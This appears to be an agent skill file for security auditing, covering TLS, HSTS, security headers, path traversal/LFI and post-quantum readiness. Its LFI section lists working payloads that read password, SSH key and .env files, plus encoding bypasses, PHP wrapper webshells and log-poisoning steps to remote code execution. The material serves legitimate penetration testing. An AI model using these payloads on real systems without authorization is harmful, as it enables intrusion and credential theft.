---
name: crypto-transport
author: Bulletdev
description: Cryptography and transport security (TLS misconfig, HSTS, security headers, path traversal/LFI, post-quantum readiness) from AnarCry knowledge base.
---

# Crypto and Transport Security

Skill for auditing cryptographic configuration, transport-layer protection, security headers and file-path handling. Use this when encountering TLS endpoints, missing headers, file-serving parameters or crypto-related configurations.

---

## When to Use

- Target serves HTTPS and you need to assess TLS configuration
- Security headers are missing or misconfigured (CSP, HSTS, X-Frame-Options, etc.)
- Parameters reference file paths, templates or downloads (LFI/path traversal)
- Assessing post-quantum cryptography readiness for compliance
- Combining findings: weak TLS + missing HSTS + cookie without Secure flag = session hijack chain

---

## 1. TLS Configuration Audit

**Reference:** `references/tls_weak_configuration.md` (CWE-326, MEDIUM)

### TLS Detection

```bash
# Protocol version enumeration
openssl s_client -connect TARGET:443 -servername TARGET -tls1
openssl s_client -connect TARGET:443 -servername TARGET -tls1_1
openssl s_client -connect TARGET:443 -servername TARGET -tls1_2
openssl s_client -connect TARGET:443 -servername TARGET -tls1_3

# Weak cipher probing
openssl s_client -connect TARGET:443 -cipher 'RC4-SHA'
openssl s_client -connect TARGET:443 -cipher 'DES-CBC3-SHA'
openssl s_client -connect TARGET:443 -cipher 'TLS_RSA_WITH_AES_128_CBC_SHA'

# Certificate chain validation
openssl s_client -connect TARGET:443 -servername TARGET </dev/null 2>/dev/null \
  | openssl x509 -noout -subject -issuer -dates -serial -fingerprint -sha256

# Full scan
nmap --script ssl-enum-ciphers -p 443,8443 TARGET
testssl.sh --severity HIGH --fast TARGET
sslyze --regular TARGET
```

### What to Flag

| Finding | Severity |
|---------|----------|
| SSLv3, TLS 1.0, TLS 1.1 accepted | HIGH (login/payment), MEDIUM (public) |
| RC4, 3DES, NULL, EXPORT ciphers | HIGH |
| RSA static key exchange (no PFS) | MEDIUM |
| Certificate expired, hostname mismatch, incomplete chain | HIGH |
| RSA key < 2048 bits or SHA-1 signature | MEDIUM |
| Self-signed on user-facing endpoint | MEDIUM |

### Alternate Ports

Always check: 443, 8443, 9443, 993, 995, 465, 587, 636. Non-standard ports often have weaker configs.

### SNI Testing

```bash
# Default cert (no SNI) - may expose internal hostnames
openssl s_client -connect TARGET:443 -noservername
# Different Host via SNI - may get weaker vhost config
openssl s_client -connect TARGET:443 -servername internal.corp.local
```

### Escalation

- TLS downgrade + MitM = credential capture (BEAST, POODLE on TLS 1.0/CBC)
- No forward secrecy + future key compromise = decrypt all past traffic
- Weak TLS on internal services + SSRF = intercept internal traffic
- Invalid cert + DNS spoofing = convincing phishing site

### TLS Key CVEs

- CVE-2014-0160 (Heartbleed) - memory disclosure via TLS heartbeat
- CVE-2014-3566 (POODLE) - SSLv3 CBC padding oracle
- CVE-2016-0800 (DROWN) - SSLv2 cross-protocol attack
- CVE-2015-4000 (Logjam) - DHE export-grade downgrade
- CVE-2016-2183 (SWEET32) - 64-bit block cipher birthday attack

---

## 2. HSTS Validation

**Reference:** `references/hsts_missing.md` (CWE-319, LOW)

### HSTS Detection

```bash
# Check HSTS header
curl -sI https://TARGET/ | grep -i strict-transport-security

# Check HTTP behavior (should 301 to HTTPS)
curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' http://TARGET/

# Check subdomains
curl -sI https://sub.TARGET/ | grep -i strict-transport-security

# Check cookie Secure flag
curl -sI https://TARGET/login | grep -i set-cookie
```

### Weak Configurations to Report

```bash
Strict-Transport-Security: max-age=0                              # disabled
Strict-Transport-Security: max-age=300                            # too short
Strict-Transport-Security: max-age=31536000                       # missing includeSubDomains
Header present only on /login, absent on /admin
Header present on HTTPS but HTTP does not redirect
Session cookie without Secure flag
```

### HSTS Escalation Chain

1. No HSTS + no HTTP redirect = first request interceptable
2. Cookie without Secure flag = cookie sent over HTTP
3. MitM on hostile network (public WiFi, ARP spoof) = session hijack
4. Missing `includeSubDomains` = subdomain can set cookies for parent domain

### HSTS Key CVEs

- CVE-2023-46218 (curl) - mixed-case domain bypasses HSTS matching
- CVE-2022-30115 (curl) - HSTS bypass via STARTTLS in non-HTTP protocols
- CVE-2021-22897 (curl) - HSTS ignores port, allowing downgrade on alt ports

---

## 3. Security Headers Audit

**Reference:** `references/security_headers_missing.md` (CWE-693, MEDIUM)

### Headers Detection

```bash
curl -sI https://TARGET/ | grep -iE \
  'content-security-policy|strict-transport-security|x-content-type-options|x-frame-options|referrer-policy|permissions-policy|cross-origin'
```

### Header Checklist

| Header | Missing Impact | Severity |
|--------|---------------|----------|
| Content-Security-Policy | XSS execution | MEDIUM-HIGH |
| X-Content-Type-Options: nosniff | MIME sniffing on uploads | MEDIUM |
| X-Frame-Options / frame-ancestors | Clickjacking | MEDIUM |
| Referrer-Policy | Token leak via Referer | LOW-MEDIUM |
| Permissions-Policy | Camera/mic/geo access | LOW |
| COOP/CORP/COEP | Cross-origin leaks | LOW |

### CSP Bypass Indicators

Flag these CSP directives as weak:

```text
script-src * 'unsafe-inline' 'unsafe-eval'        # effectively no CSP
script-src 'self' https: data: blob:               # too broad
script-src 'self' *.googleapis.com *.cloudflare.com # JSONP gadgets
Content-Security-Policy-Report-Only: ...            # does not block
```

### CSP Bypass Techniques

- JSONP endpoint in allowlist: `/api/jsonp?callback=alert`
- Angular/Vue template expression gadget
- Missing `base-uri` + `<base href="https://evil.com/">`
- Missing `object-src` + legacy plugin
- `script-src 'self'` + JS file upload on same origin

### Clickjacking Test

```html
<iframe src="https://TARGET/account/settings" width="800" height="600"></iframe>
```

If authenticated page loads in iframe without `X-Frame-Options` or `frame-ancestors`, it is frameable.

### MIME Sniffing Test

Upload a file with HTML content but `Content-Type: image/png`. If browser renders it as HTML without `X-Content-Type-Options: nosniff`, the finding is confirmed.

### Headers Key CVEs

- CVE-2023-29489 (cPanel) - XSS with no CSP in proxy error pages
- CVE-2020-6519 (Chrome) - CSP bypass via bookmarklets
- CVE-2020-5902 (F5 BIG-IP) - RCE amplified by missing CSP/X-Frame-Options

---

## 4. Path Traversal / LFI

**Reference:** `references/lfi.md` (CWE-22, HIGH)

### Target Parameters

Watch for: `file`, `path`, `page`, `template`, `lang`, `locale`, `include`, `view`, `doc`, `download`, `filename`, `image`, `attachment`, `module`, `theme`, `layout`.

### Basic Payloads

```text
../../../../etc/passwd
../../../../etc/shadow
../../../../proc/self/environ
../../../../home/user/.ssh/id_rsa
../../../../var/www/html/.env
../../../../app/config/database.yml
```

### Encoding Bypasses

```text
# Standard URL encoding
..%2f..%2f..%2f..%2fetc%2fpasswd

# Double URL encoding (bypass single-decode filters)
..%252f..%252f..%252fetc%252fpasswd
%252e%252e%252f%252e%252e%252fetc%252fpasswd

# Overlong UTF-8 (bypass normalization)
%c0%ae%c0%ae%c0%af
%e0%80%ae%e0%80%ae%e0%80%af

# Null byte (PHP < 5.3.4)
../../../../etc/passwd%00
../../../../etc/passwd%00.jpg

# Semicolon (IIS, Tomcat)
..;/..;/..;/etc/passwd

# Mixed separators
..\/..\/..\/etc/passwd
....//....//....//etc/passwd

# Dot-dot-slash stripping bypass
..././..././..././etc/passwd
```

### PHP Wrappers (when PHP backend detected)

```text
php://filter/convert.base64-encode/resource=index.php
php://filter/read=convert.base64-encode/resource=../config.php
php://input                                   # POST body as include
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUW2NdKTs/Pg==
expect://id
zip://uploads/avatar.zip%23shell.php
phar://uploads/avatar.phar/shell.php
```

### Log Poisoning (LFI to RCE)

1. Inject PHP in User-Agent: `<?php system($_GET['c']); ?>`
2. Include the log file: `../../../../var/log/apache2/access.log`
3. Execute: `?file=../../../../var/log/apache2/access.log&c=id`

Also try: `/var/log/nginx/access.log`, `/proc/self/fd/2`

### Windows Targets

```text
..\..\..\..\windows\win.ini
..%5c..%5c..%5cwindows%5cwin.ini
C:\inetpub\wwwroot\web.config
C:\Users\Administrator\.ssh\id_rsa
```

### LFI Escalation Chain

1. Path traversal -> read `.env` / `config.php` -> database credentials
2. LFI + log poisoning -> RCE
3. LFI + `php://input` -> RCE
4. LFI + file upload -> upload `.jpg` with PHP code, include via LFI -> RCE
5. Read SSH keys -> direct server login

### LFI Key CVEs

- CVE-2021-41773 (Apache 2.4.49) - path normalization bypass with `%2e`
- CVE-2021-42013 (Apache 2.4.50) - double-encoding bypass of above fix (`%%32%65`)
- CVE-2019-19781 (Citrix ADC) - pre-auth path traversal to RCE
- CVE-2024-4577 (PHP Windows CGI) - arg injection via Best-Fit encoding
- CVE-2024-23897 (Jenkins CLI) - file read via `@` argument expansion

---

## 5. Post-Quantum Readiness

**Reference:** `references/post_quantum_readiness.md` (CWE-311, LOW)

### PQC Detection

```bash
# Check hybrid PQC group support
openssl s_client -connect TARGET:443 -servername TARGET -groups X25519MLKEM768 -tls1_3

# List supported groups
testssl.sh --protocols --groups TARGET

# Check local stack
openssl version -a
openssl list -kem-algorithms | grep -i mlkem
```

### Readiness Indicators

| Indicator | Status |
|-----------|--------|
| TLS 1.3 enabled | Prerequisite |
| X25519MLKEM768 or SecP256r1MLKEM768 negotiated | Ready |
| OpenSSL 3.5+ / BoringSSL / AWS-LC | Library support |
| ML-DSA planned for certificates | Signature migration |
| Crypto inventory documented | Organizational readiness |

### Risk Context

- **Harvest now, decrypt later** - state actors capture encrypted traffic today for future quantum decryption
- Priority targets: healthcare, financial, government, long-lived secrets
- Not exploitable today - LOW/INFO severity
- Flag when data has 10+ year confidentiality requirement

---

## Methodology Summary

1. **TLS first:** enumerate protocols, ciphers, certificate chain on all HTTPS ports
2. **Headers second:** audit all security headers on HTML responses, check variance across endpoints
3. **HSTS + cookies:** verify HSTS presence, HTTP redirect, and Secure cookie flag together
4. **File parameters:** test any file-referencing parameter with traversal payloads
5. **Escalate combinations:** weak TLS + no HSTS + cookie without Secure = real session hijack scenario
6. **Document context:** TLS 1.0 on payment flow is HIGH; on public health check is LOW

## False Positive Awareness

- CDN terminates TLS before origin - scanner may test edge, not what users see
- Headers absent on API JSON responses - browsers don't render JSON as HTML
- LFI parameter returns 404 or generic error - validation works server-side
- HSTS absent but port 80 is closed - no downgrade vector
- PQC groups absent but only ephemeral data processed - low HNDL risk
